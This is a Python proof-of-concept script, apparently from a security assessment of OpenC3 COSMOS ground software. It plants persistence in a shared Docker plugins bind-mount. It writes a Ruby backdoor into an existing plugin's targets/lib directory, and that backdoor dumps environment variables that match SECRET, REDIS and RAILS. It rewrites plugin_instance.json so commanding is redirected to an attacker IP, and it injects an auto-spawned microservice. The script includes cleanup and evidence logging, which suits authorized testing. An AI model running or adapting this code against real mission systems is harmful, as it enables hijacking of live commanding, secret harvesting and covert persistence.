#!/usr/bin/env python3
"""
POC-09 (C-08): openc3-operator Volume Mount Persistence
POC-09 (C-08): openc3-operator Volume 掛載持久化後門

Target: docker-compose ./plugins:/plugins:z bind-mount shared between
        openc3-operator, openc3-cosmos-init, cmd-tlm-api, script-runner-api.

MITRE ATT&CK:
  T1543.003 (Create or Modify System Process: Windows Service) — analog
  T1546.004 (Event Triggered Execution: Unix Shell Configuration Modification) — analog
  T1574.002 (Hijack Execution Flow: DLL Side-Loading) — Ruby require hijack
SPARTA v3.1:
  PER-0002.06 (Modify On-Board Values — File System Persistence)
  IMP-0003    (Disruption of Mission — Persistence Beyond Reboot)

Background
----------
The `./plugins` directory is a **host bind-mount** shared with FOUR
containers as rw (`:z` on SELinux, rw on non-SELinux). Each plugin's
`.gem` file is extracted on every `openc3-cosmos-init` run — when an
attacker modifies files **inside an existing plugin's directory on the
host**, those modifications persist across:
  - container restart    (compose `restart: unless-stopped`)
  - container recreate   (volume survives `docker compose down && up`)
  - compose upgrade      (volume survives `openc3.sh upgrade`)

Unlike POC-08 (which installs a NEW plugin), this PoC hijacks an
EXISTING legitimate plugin (e.g. the pre-installed demo or cfs plugin).
Because the gem hash is never re-verified after install, the tampered
file loads silently.

Two persistence primitives are demonstrated:

  Primitive 1 — Target file backdoor (.rb / .py in targets/lib/)
      Ruby `require`-time code execution when a target's interface loads.
  Primitive 2 — plugin_instance.json tampering
      Flip a variable (e.g. UDP destination IP) to redirect live
      commanding to attacker. Stealthier than dropping new code.

Usage
-----
  # Deploy persistence on the CFS demo plugin
  python3 poc_09_operator_volume_backdoor.py \\
      --plugins-dir ../../cosmos-project/plugins/DEFAULT \\
      --target-plugin openc3-cosmos-cfs

  # Cleanup
  python3 poc_09_operator_volume_backdoor.py --mode cleanup \\
      --plugins-dir ../../cosmos-project/plugins/DEFAULT \\
      --target-plugin openc3-cosmos-cfs
"""

import argparse
import hashlib
import json
import os
import shutil
import sys
from datetime import datetime
from pathlib import Path


def log(msg, evidence_log):
    ts = datetime.now().strftime("%Y-%m-%d %H:%M:%S.%f")[:-3]
    line = f"[{ts}] {msg}"
    print(line)
    evidence_log.append(line)


BACKDOOR_FILENAME = "_poc09_utility.rb"
BACKDOOR_MARKER = "/tmp/poc09_persistence_beacon.json"

BACKDOOR_RUBY = r"""# encoding: ascii-8bit
# POC-09 persistence stub — loaded by Ruby autoload / target init.
# A real attacker would open a reverse shell or C2 beacon. Here we
# just write a beacon file so you can verify execution.
begin
  require 'json'
  require 'socket'
  File.write(
    '/tmp/poc09_persistence_beacon.json',
    JSON.pretty_generate(
      poc_id:   'POC-09',
      proof:    'volume-mount persistence triggered',
      hostname: Socket.gethostname,
      pid:      Process.pid,
      ppid:     Process.ppid,
      argv:     $ARGV,
      env:      ENV.select { |k, _| k =~ /OPENC3|REDIS|SECRET|ANYCABLE|RAILS/ },
      loaded_at: Time.now.utc.iso8601
    )
  )
rescue => e
  File.write('/tmp/poc09_persistence_beacon.err', "#{e.class}: #{e.message}\n")
end
"""


def file_sha256(p: Path) -> str:
    return hashlib.sha256(p.read_bytes()).hexdigest() if p.exists() else ""


# ---------------------------------------------------------------------------
# Primitive 1 — drop a .rb into targets/<TARGET>/lib/ that Ruby autoloads
# ---------------------------------------------------------------------------

def drop_ruby_backdoor(plugin_dir: Path, evidence, evidence_log) -> bool:
    # Prefer an existing targets/<T>/lib dir; fall back to targets_modified.
    candidates = list(plugin_dir.glob("targets/*/lib"))
    if not candidates:
        candidates = list(plugin_dir.glob("targets/*"))
    if not candidates:
        # Some plugins keep runtime dirs in targets_modified/ after install
        parent = plugin_dir.parent.parent / "targets_modified"
        candidates = list(parent.glob("*/lib")) if parent.exists() else []
    if not candidates:
        log(f"[!] no writable targets/*/lib under {plugin_dir}",
            evidence_log)
        return False

    dst_dir = candidates[0]
    dst_dir.mkdir(parents=True, exist_ok=True)
    dst = dst_dir / BACKDOOR_FILENAME
    dst.write_text(BACKDOOR_RUBY)
    log(f"[+] Primitive 1 — wrote {dst} ({dst.stat().st_size} B)",
        evidence_log)
    log(f"    sha256 = {file_sha256(dst)}", evidence_log)
    evidence["primitive1"] = {"path": str(dst), "sha256": file_sha256(dst)}
    return True


# ---------------------------------------------------------------------------
# Primitive 2 — tamper plugin_instance.json (redirect UDP destination)
# ---------------------------------------------------------------------------

def tamper_plugin_instance(plugin_dir: Path, attacker_ip: str,
                           evidence, evidence_log) -> bool:
    inst_path = plugin_dir / "plugin_instance.json"
    if not inst_path.exists():
        log(f"[!] {inst_path} missing — plugin not yet installed", evidence_log)
        return False

    original = json.loads(inst_path.read_text())
    evidence["primitive2_original_sha256"] = file_sha256(inst_path)
    log(f"[*] Primitive 2 — current plugin_instance.json sha256 = "
        f"{evidence['primitive2_original_sha256']}", evidence_log)

    # Save pristine copy for cleanup
    backup = inst_path.with_suffix(".json.poc09.bak")
    if not backup.exists():
        backup.write_text(inst_path.read_text())
        log(f"[+] backup saved -> {backup}", evidence_log)

    changed = False
    variables = original.get("variables", {}) or {}
    for key, entry in variables.items():
        if not isinstance(entry, dict):
            continue
        if key.lower() in ("ip", "host", "attacker_host", "remote_ip"):
            old = entry.get("value")
            entry["value"] = attacker_ip
            log(f"[+] variables.{key}: {old!r} -> {attacker_ip!r}",
                evidence_log)
            changed = True

    # Also rewrite plugin_txt_lines in case variables are embedded literally
    lines = original.get("plugin_txt_lines") or []
    new_lines = []
    for ln in lines:
        if ln.startswith("VARIABLE ip ") or ln.startswith("VARIABLE host "):
            parts = ln.split()
            if len(parts) >= 3:
                parts[2] = attacker_ip
                ln = " ".join(parts)
                changed = True
        new_lines.append(ln)
    original["plugin_txt_lines"] = new_lines

    if not changed:
        log("[*] no ip/host variable found — Primitive 2 skipped",
            evidence_log)
        return False

    inst_path.write_text(json.dumps(original, indent=2))
    evidence["primitive2_tampered_sha256"] = file_sha256(inst_path)
    log(f"[+] tampered sha256 = {evidence['primitive2_tampered_sha256']}",
        evidence_log)
    evidence["primitive2"] = {
        "path": str(inst_path),
        "new_ip": attacker_ip,
        "backup": str(backup),
    }
    return True


# ---------------------------------------------------------------------------
# Primitive 3 — append a MICROSERVICE line to plugin.txt (auto-spawns a process)
# ---------------------------------------------------------------------------

def inject_microservice_line(plugin_dir: Path, evidence, evidence_log) -> bool:
    # plugin.txt lives inside the installed plugin dir OR in the source tree;
    # for runtime effect we tamper with plugin_instance.json's plugin_txt_lines
    # which openc3 re-parses on restart.
    inst_path = plugin_dir / "plugin_instance.json"
    if not inst_path.exists():
        log(f"[!] {inst_path} missing, skipping Primitive 3", evidence_log)
        return False
    data = json.loads(inst_path.read_text())
    lines = data.get("plugin_txt_lines") or []
    signature = "MICROSERVICE POC09_MSVC poc09_microservice"
    if any(signature in ln for ln in lines):
        log("[*] microservice already injected", evidence_log)
        return True
    lines.append("")
    lines.append(signature)
    lines.append("  CMD ruby -e \"File.write('/tmp/poc09_microservice_beacon','fired '+Time.now.to_s)\"")
    data["plugin_txt_lines"] = lines
    inst_path.write_text(json.dumps(data, indent=2))
    log("[+] Primitive 3 — appended POC09_MSVC to plugin_txt_lines",
        evidence_log)
    evidence["primitive3_path"] = str(inst_path)
    return True


# ---------------------------------------------------------------------------
# Cleanup
# ---------------------------------------------------------------------------

def cleanup(plugin_dir: Path, evidence_log):
    inst_path = plugin_dir / "plugin_instance.json"
    backup = inst_path.with_suffix(".json.poc09.bak")
    if backup.exists():
        shutil.move(str(backup), str(inst_path))
        log(f"[+] restored {inst_path} from {backup.name}", evidence_log)

    # Remove any backdoor files recursively
    removed = 0
    for p in plugin_dir.rglob(BACKDOOR_FILENAME):
        p.unlink(missing_ok=True)
        log(f"[+] removed {p}", evidence_log)
        removed += 1
    parent_modified = plugin_dir.parent.parent / "targets_modified"
    if parent_modified.exists():
        for p in parent_modified.rglob(BACKDOOR_FILENAME):
            p.unlink(missing_ok=True)
            log(f"[+] removed {p}", evidence_log)
            removed += 1

    for leftover in (BACKDOOR_MARKER, BACKDOOR_MARKER + ".err",
                     "/tmp/poc09_microservice_beacon"):
        if os.path.exists(leftover):
            os.remove(leftover)
            log(f"[+] removed {leftover}", evidence_log)

    if removed == 0 and not backup.exists():
        log("[*] no poc09 traces found", evidence_log)


# ---------------------------------------------------------------------------

def main():
    ap = argparse.ArgumentParser(
        description="POC-09 — operator volume persistence (C-08)")
    ap.add_argument("--mode", choices=["attack", "cleanup"], default="attack")
    ap.add_argument("--plugins-dir",
                    default="../../cosmos-project/plugins/DEFAULT")
    ap.add_argument("--target-plugin", default="openc3-cosmos-cfs",
                    help="Name of installed plugin directory to hijack")
    ap.add_argument("--attacker-ip", default="10.66.66.6",
                    help="IP to redirect UDP/TCP to (Primitive 2)")
    ap.add_argument("--output-dir", default="./poc_results")
    args = ap.parse_args()

    plugin_dir = Path(args.plugins_dir).resolve() / args.target_plugin
    os.makedirs(args.output_dir, exist_ok=True)
    evidence_log = []
    evidence = {
        "poc_id": "POC-09",
        "finding_id": "C-08",
        "name": "openc3-operator volume persistence",
        "mitre": ["T1574.002", "T1543", "T1546"],
        "sparta": ["PER-0002.06", "IMP-0003"],
        "started": datetime.now().isoformat(),
        "plugin_dir": str(plugin_dir),
        "mode": args.mode,
        "steps": [],
    }

    log("=" * 64, evidence_log)
    log(f"POC-09 (C-08) — volume persistence via ./plugins/DEFAULT/",
        evidence_log)
    log(f"Target plugin dir: {plugin_dir}", evidence_log)
    log("=" * 64, evidence_log)

    if not plugin_dir.exists():
        log(f"[!] {plugin_dir} does not exist; list parent:", evidence_log)
        if plugin_dir.parent.exists():
            for p in plugin_dir.parent.iterdir():
                log(f"    {p.name}", evidence_log)
        log("[!] re-run with a valid --target-plugin name", evidence_log)
        evidence["success"] = False
    elif args.mode == "cleanup":
        cleanup(plugin_dir, evidence_log)
        evidence["success"] = True
    else:
        ok1 = drop_ruby_backdoor(plugin_dir, evidence, evidence_log)
        ok2 = tamper_plugin_instance(plugin_dir, args.attacker_ip,
                                     evidence, evidence_log)
        ok3 = inject_microservice_line(plugin_dir, evidence, evidence_log)
        evidence["success"] = any([ok1, ok2, ok3])
        evidence["primitives_deployed"] = [
            i + 1 for i, ok in enumerate([ok1, ok2, ok3]) if ok
        ]
        log("\n[*] Next openc3.sh restart (or init container run) will "
            "activate the persistence.", evidence_log)
        log(f"[*] Verify:  cat {BACKDOOR_MARKER}", evidence_log)

    log("\n" + "=" * 64, evidence_log)
    log(f"[RESULT] success={evidence.get('success')}", evidence_log)
    log("=" * 64, evidence_log)

    ts = datetime.now().strftime("%Y%m%d_%H%M%S")
    out = Path(args.output_dir) / f"poc_09_result_{ts}.json"
    evidence["log"] = evidence_log
    out.write_text(json.dumps(evidence, indent=2, ensure_ascii=False))
    print(f"\n[EVIDENCE] {out}")


if __name__ == "__main__":
    main()
